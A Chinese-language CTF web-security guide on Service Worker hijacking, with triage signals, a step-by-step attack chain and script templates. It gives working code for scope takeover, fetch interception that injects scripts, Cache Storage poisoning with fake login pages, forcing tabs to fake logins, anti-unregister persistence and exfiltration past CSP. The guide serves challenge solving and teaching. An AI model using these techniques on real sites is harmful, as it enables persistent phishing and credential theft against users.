---
title: "CTF Web - Service Worker 劫持与持久化"
categories: ["web"]
topics:
  - "Service Worker 注册与作用域"
  - "持久化控制"
  - "Cache Storage 投毒"
  - "Clients API"
  - "importScripts"
  - "Navigation Preload"
signals:
  - "题目要求上传任意 JS 或存在 XSS，且需要跨页面持久化"
  - "响应头出现 Service-Worker-Allowed 或路径下可控 /sw.js"
  - "站点有注册过 Service Worker 的痕迹（caches 有内容）"
  - "目标利用后关掉标签页仍要生效，或要求绕过 CSP 持续执行"
  - "题面出现 navigator.serviceWorker、caches、fetch 事件等前端 API"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - Service Worker 劫持与持久化

> **适用版本**：Chrome/Firefox 当前版本 Service Worker 实现；作用域与 Secure Context 限制需实测
> **最后更新**：2026-12-09
> **覆盖**：注册条件与作用域夺取、离线持久化、Cache Storage 投毒、Clients 控制面、CSP 与 importScripts、常见 CTF 打法
> **参考**：MDN Service Worker API 文档、W3C Service Workers 规范、web.dev 教程

**与既有文章的分工**：`web-client-side-path-traversal.md` 只把 Service Worker 当作一句话的利用点；本文专攻 SW 注册、作用域夺取与持久化控制面。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：存在任意 JS 上传或可控静态托管。** 站点提供头像、主题、插件、模板、日志导出等上传点，且返回的 MIME 或扩展名可被改成 `text/javascript`。Service Worker 脚本本质是一个同源 JS 文件，只要它能被浏览器以脚本方式取回，就可能成为注册载体。先确认上传目录的 `Content-Type`、`X-Content-Type-Options` 与 `Content-Disposition` 三个头。

**信号二：响应头出现 `Service-Worker-Allowed`。** 这个头是服务端主动放宽作用域的唯一合法方式，出现即说明该路径被设计成可注册 SW 的入口，通常题目会在此处留缺口。抓包看任意静态资源响应，重点看 `/sw.js`、`/service-worker.js`、`/static/*.js`。

**信号三：站点已注册过 SW 的痕迹。** DevTools → Application → Service Workers 有注册记录，或 Cache Storage 下存在非空 cache（如 `workbox-precache-v2`、`v1`、`static-v3`）。这说明站点已有 SW 基础设施与缓存策略，攻击面从"能否注册"转为"能否覆盖或劫持既有 SW"。

**信号四：XSS 之后要求跨页面、跨会话生效。** 题面写"关闭标签页后依然生效""访问任意页面都弹出 flag""需要持久化控制"，普通 XSS 在页面卸载后即失效，必须靠 SW 的 `fetch` 拦截 + `clients.claim()` 才能覆盖后续导航。

**信号五：题面直接点名前端 API。** 出现 `navigator.serviceWorker`、`caches.open`、`respondWith`、`clients.matchAll`、`importScripts`、`Navigation Preload` 等词，基本可判定考点在 SW 控制面，而不是传统后端漏洞。

Triage 决策（按序命中即停）：

1. 页面非 HTTPS 且非 localhost —— 放弃 SW 路线，Secure Context 不满足，转普通 XSS 或后端。
2. 已有可控同源 JS 且路径目录足够浅 —— 直接走"注册 + 作用域夺取"。
3. 只能写入深层目录但存在 `../` 归一化、alias、后缀或 `Service-Worker-Allowed` 缺口 —— 走"作用域绕过"。
4. 存在既有 SW 且其 `importScripts` 引用了可控资源 —— 走"劫持既有 SW"，无需重新注册。
5. 只能控制缓存内容（如可写 Cache API 的业务功能）—— 走"Cache Storage 投毒"。
6. 全部不可行但仍可执行一次 XSS —— 用 XSS 现场注册 SW，再 `clients.claim()` 扩散。

## 核心知识点

### 1. 注册条件与作用域边界

Service Worker 只在 Secure Context 可用：HTTPS，或 `http://localhost`、`http://127.0.0.1`。注册必须同源，脚本响应 MIME 必须是 JS（`text/javascript`、`application/javascript`），且不能是 30x 重定向。作用域默认由脚本 URL 所在目录推导，`register` 的 `scope` 参数不能越出该目录，除非响应头显式给出 `Service-Worker-Allowed`。

```js
// scope 由脚本路径决定：/js/app/sw.js → 默认 scope 为 /js/app/
navigator.serviceWorker.register('/js/app/sw.js')
  .then(reg => console.log('实际 scope =', reg.scope));
// 服务端若要放开到根，必须同时返回：
// Content-Type: text/javascript
// Service-Worker-Allowed: /
```

失败分支：脚本在 `/js/app/` 下却想拿 `/` 作用域，未带 `Service-Worker-Allowed` 时 `register` 抛 `SecurityError`，或 scope 被静默压回 `/js/app/`。

### 2. 作用域夺取的三种现实路径

第一，直接把可控 JS 放到越浅越好的目录，脚本目录即作用域上界。第二，利用路径归一化差异：`/upload/../sw.js`、`%2e%2e%2f`、双斜杠 `/a//b`、大小写与 `;` 参数、`.json` 后缀被当 JS 解析，使实际脚本 URL 与 scope 判定不一致。第三，服务端 `alias`、软链接、CDN 回源把深层目录映射到根路径，注册 URL 落在浅层。

```js
// 归一化差异：前端看到的路径与服务端解析的路径可能不同
await navigator.serviceWorker.register('/uploads/x.js/../../sw.js');
// 若服务端把 /uploads 反代到根目录，scope 可能落到 /
const reg = await navigator.serviceWorker.getRegistration();
console.log(reg && reg.scope); // 以实际 scope 为准，不要靠猜
```

失败分支：中间层对 `..` 做了严格归一化并返回 404，或脚本响应被加 `X-Content-Type-Options: nosniff` 且 MIME 为 `text/plain`，注册被直接拒绝。

### 3. 持久化与 fetch 劫持

SW 一旦激活，会在浏览器内长期驻留，关闭标签页、重启浏览器（未清站点数据）仍然存在。`install` 里 `skipWaiting()` 让新 SW 立即接管，`activate` 里 `clients.claim()` 让已打开的页面立刻受控。随后在 `fetch` 事件里 `respondWith`，即可对后续所有导航与子资源响应做任意改写：注入脚本、替换页面、伪造登录框。

```js
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', e => e.waitUntil(clients.claim()));
self.addEventListener('fetch', e => {
  if (e.request.mode !== 'navigate') return;
  e.respondWith(fetch(e.request).then(r => r.text()).then(html =>
    new Response(html.replace('</body>',
      '<script src="/inject.js"></script></body>'),
      { headers: { 'Content-Type': 'text/html' } })));
});
```

失败分支：`respondWith` 内部网络请求失败会返回错误页而非原页面，容易暴露；不调用 `clients.claim()` 时，已打开的旧页面要刷新一次才受控。

### 4. Cache Storage 投毒

SW 通常用 cache-first 策略读缓存，因此可直接 `caches.open` + `put` 预置恶意响应，覆盖 `/login`、`/static/app.js`、`/index.html` 等稳定 URL。投毒后即使后端完全正常，页面拿到的仍是缓存里的伪造内容。注意 key 必须与请求 URL 完全一致（含 query），否则 `match` 不命中。

```js
const c = await caches.open('v1');
await c.put('/login', new Response(fakeLoginHtml,
  { headers: { 'Content-Type': 'text/html' } }));
await c.put('/static/app.js', new Response(evilJs,
  { headers: { 'Content-Type': 'text/javascript' } }));
console.log(await c.keys()); // 枚举已有 key，先看清站点缓存了哪些 URL
```

失败分支：站点用带 hash 的文件名（`app.3f9c.js`）或 `cache: 'no-store'` 的请求，`put` 的 key 对不上，投毒不生效。

### 5. Clients API 控制面

`clients.matchAll()` 能枚举当前 origin 下受控（或加 `includeUncontrolled` 后全部）的窗口，是 SW 做横向扩散的核心。可以 `postMessage` 向页面下发指令、`navigate` 强制跳转、`openWindow` 打开新窗口。SW 自身没有 DOM，读不到 `document.cookie`、`localStorage`，必须靠页面侧监听消息回传。

```js
const list = await clients.matchAll({ type: 'window', includeUncontrolled: true });
for (const c of list) {
  c.postMessage({ cmd: 'collect' }); // 页面侧监听并回传数据
}
const target = list.find(c => c.url.includes('/admin'));
if (target) target.navigate('/fake-login');
```

失败分支：`includeUncontrolled` 省略时只能看到已受控页面，刚打开的标签页可能不在列表里；跨源 client 永远不可见。

### 6. importScripts 与 CSP 差异

SW 是独立的 worker 上下文，页面 CSP 的 `script-src` 不约束 SW 内部执行，SW 里可以 `importScripts` 拉取同源脚本，经典 worker 对跨源脚本也较宽松。但注册动作本身受 `worker-src`（回退 `child-src`、`script-src`）约束，`worker-src 'none'` 会直接掐死注册。模块化 worker（`type: 'module'`）改用 `import`，跨源需要 CORS。

```js
self.importScripts('/static/evil.js');            // 同源，直接执行
self.importScripts('https://cdn.example/x.js');   // 经典 worker 跨源通常可行
// 页面响应头：Content-Security-Policy: worker-src 'none'
// 此时 register() 被拦截，与 SW 内部 CSP 无关
```

失败分支：页面有 `worker-src 'none'` 或 `sandbox` 指令时根本无法注册；SW 响应自身带 CSP 头会限制其内部 `eval`/`importScripts`。

## 攻击链与解题流程

### Step 1：确认注册面与现有 SW

**目的**：判断能否注册、作用域能到多深、是否已有 SW 可劫持。

**命令**：

```js
// DevTools Console 执行
const regs = await navigator.serviceWorker.getRegistrations();
console.log(regs.map(r => [r.scope, r.active && r.active.scriptURL]));
console.log(await caches.keys());
```

**失败分支**：`getRegistrations` 返回空但 Application 面板有记录，说明是别的 scope 或已 unregister，需换路径重新探测。

### Step 2：拿到同源可控 JS 托管点

**目的**：获得一个返回 `text/javascript`、路径尽量浅的脚本 URL。

**命令**：

```bash
curl -sI https://target/uploads/avatar.js | grep -iE 'content-type|nosniff|disposition'
curl -s "https://target/upload" -F 'file=@sw.js;type=application/javascript;filename=sw.js'
```

**失败分支**：响应带 `Content-Disposition: attachment` 或 `nosniff` + `text/plain`，浏览器拒绝当脚本执行，需换上传点或改扩展名/Content-Type。

### Step 3：注册并夺取作用域

**目的**：让 SW 以尽可能宽的 scope 激活。

**命令**：

```js
const reg = await navigator.serviceWorker.register('/uploads/sw.js', { scope: '/' });
console.log(reg.scope);
await navigator.serviceWorker.ready;
```

**失败分支**：抛 `SecurityError` 说明 scope 越界且无 `Service-Worker-Allowed`；抛 `TypeError` 多为 MIME 或重定向问题。

### Step 4：植入劫持逻辑与缓存投毒

**目的**：让后续导航与子资源都被改写，形成稳定控制。

**命令**：

```js
// sw.js 内：activate 时接管并预置伪造页面
self.addEventListener('activate', e => e.waitUntil((async () => {
  const c = await caches.open('v1');
  await c.put('/login', new Response(fakeHtml,
    { headers: { 'Content-Type': 'text/html' } }));
  await clients.claim();
})()));
```

**失败分支**：`put` 的 key 与真实请求不一致导致不命中；未 `skipWaiting` 时新逻辑要等所有旧页面关闭才生效。

### Step 5：持久化验证与横向扩散

**目的**：确认关掉标签页后仍生效，并向其它页面扩散。

**命令**：

```js
// 关闭标签页后重新打开，或新开标签访问任意同源路径
const list = await clients.matchAll({ includeUncontrolled: true });
list.forEach(c => c.navigate('/login'));
```

**失败分支**：仅在受控页面生效、新标签不受控，说明 `clients.claim()` 未执行或 scope 未覆盖该路径。

## 常见变体与绕过

- **`Service-Worker-Allowed` 宽松**：服务端对整站静态资源都回 `Service-Worker-Allowed: /`，任意深层 JS 都能拿根作用域。
- **路径归一化绕过**：`/a/../sw.js`、`%2e%2e%2f`、`//`、`;` 参数、大小写差异，让前端 scope 判定与服务端解析错位。
- **后缀伪装**：`.json`、`.txt`、`.svg` 上传后由服务端以 JS MIME 返回，或借 `importScripts` 间接加载。
- **劫持既有 SW**：不改注册，只在既有 `importScripts` 目标或缓存 key 上做覆盖，隐蔽性最高。
- **Navigation Preload 时序**：开启 preload 后 `fetch` 事件先拿到网络响应，可在此窗口做响应替换或竞态利用。
- **反卸载对抗**：监听 `updatefound` 与 `unregister`，在页面里周期性检查 `getRegistration()` 并重新注册。

## 工具与脚本模板

Puppeteer 自动化验证模板（本地复现用）：

```js
const puppeteer = require('puppeteer');
(async () => {
  const b = await puppeteer.launch({ headless: false });
  const p = await b.newPage();
  await p.goto('https://target/', { waitUntil: 'networkidle0' });
  await p.evaluate(async () => {
    const r = await navigator.serviceWorker.register('/uploads/sw.js', { scope: '/' });
    await navigator.serviceWorker.ready;
    return r.scope;
  });
  await p.reload();                       // 让页面进入受控状态
  console.log(await p.evaluate(() => navigator.serviceWorker.controller?.scriptURL));
  await b.close();
})();
```

作用域探测片段，用来确认一个可控 JS 最多能拿到多宽的 scope：

```js
for (const s of ['/', '/js/', '/uploads/', '/uploads/../']) {
  try {
    const r = await navigator.serviceWorker.register('/uploads/sw.js', { scope: s });
    console.log('OK', s, '->', r.scope);
  } catch (e) { console.log('FAIL', s, e.name); }
}
```

已有 SW 的劫持检查，看它拉了哪些外部脚本与缓存了哪些 URL：

```js
const regs = await navigator.serviceWorker.getRegistrations();
for (const r of regs) {
  const w = r.active || r.waiting || r.installing;
  console.log(r.scope, w && w.scriptURL);
}
for (const k of await caches.keys()) {
  const c = await caches.open(k);
  console.log(k, (await c.keys()).map(x => x.url));
}
```

DevTools 侧要点：Application → Service Workers 看 scope 与状态（activated/waiting/redundant），勾选 Update on reload 便于迭代；`chrome://serviceworker-internals` 可直接 Start/Stop/Unregister；Cache Storage 面板可手工检查投毒 key 是否命中。抓包时注意 SW 脚本自身的请求会带 `Service-Worker: script` 头，可据此确认服务端是否把它当普通资源处理。

上报/回传链路：SW 无 DOM，把收集到的页面数据通过 `postMessage` 交给页面，再由页面 `fetch` 外带；若同源有上传接口，也可直接在 SW 内 `fetch` 发送，因为 SW 的 `fetch` 不受页面 CSP `connect-src` 约束。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
| --- | --- | --- |
| 用 HTTP 非 localhost 测试 | `register` 直接抛错或 API 不存在 | 必须 HTTPS 或 localhost/127.0.0.1 |
| 认为 `scope` 参数可任意指定 | 抛 `SecurityError` | scope 不得越出脚本目录，除非有 `Service-Worker-Allowed` |
| 上传后立刻期望生效 | 页面仍加载旧内容 | 需 `skipWaiting` + `clients.claim()`，或刷新一次 |
| 在 SW 内读 cookie | 报 `document is not defined` | SW 无 DOM，须 `postMessage` 让页面回传 |
| 缓存 key 与请求不一致 | `caches.match` 返回 undefined | key 必须含完整 path 与 query |
| 忽略 `worker-src` CSP | 注册被静默拦截 | 检查页面 CSP 的 `worker-src`/`child-src`/`sandbox` |

验证顺序建议：先看 `registration.scope` 是否达到预期，再看 `navigator.serviceWorker.controller` 是否非空，最后关标签重开确认持久化，三步都过才算利用成功。

## 进阶方向

- 研究 Workbox 生成的 SW 中 `precacheAndRoute` 的 manifest 可写性，直接污染预缓存清单。
- 关注 `Navigation Preload` 与 `fetch` 竞态，在网络响应替换窗口内做精细化改写。
- 探索 SW 与 `SharedWorker`、`BroadcastChannel` 组合的跨标签扩散链路。
- 分析浏览器对 SW 脚本的 HTTP 缓存行为，利用 `max-age` 造成的旧脚本驻留。
- 追踪规范演进中的 `Service-Worker-Allowed` 收紧与 partition 化存储对持久化的削弱。

## 参考来源

1. MDN — Service Worker API（注册、作用域与生命周期总览），https://developer.mozilla.org/docs/Web/API/Service_Worker_API ，访问于 2026-12-09
2. W3C — Service Workers 规范（Secure Context、scope 与 Service-Worker-Allowed 定义），https://w3c.github.io/ServiceWorker/ ，访问于 2026-12-09
3. web.dev — Service Workers 教程（缓存策略与 fetch 事件实践），https://web.dev/articles/service-workers ，访问于 2026-12-09
4. MDN — Service Worker API（Clients 接口与 postMessage 用法入口），https://developer.mozilla.org/docs/Web/API/Service_Worker_API ，访问于 2026-12-09
5. W3C — Service Workers 规范（fetch 事件与 respondWith 语义入口），https://w3c.github.io/ServiceWorker/ ，访问于 2026-12-09
6. web.dev — Service Workers 教程（离线持久化与缓存投毒防御视角），https://web.dev/articles/service-workers ，访问于 2026-12-09
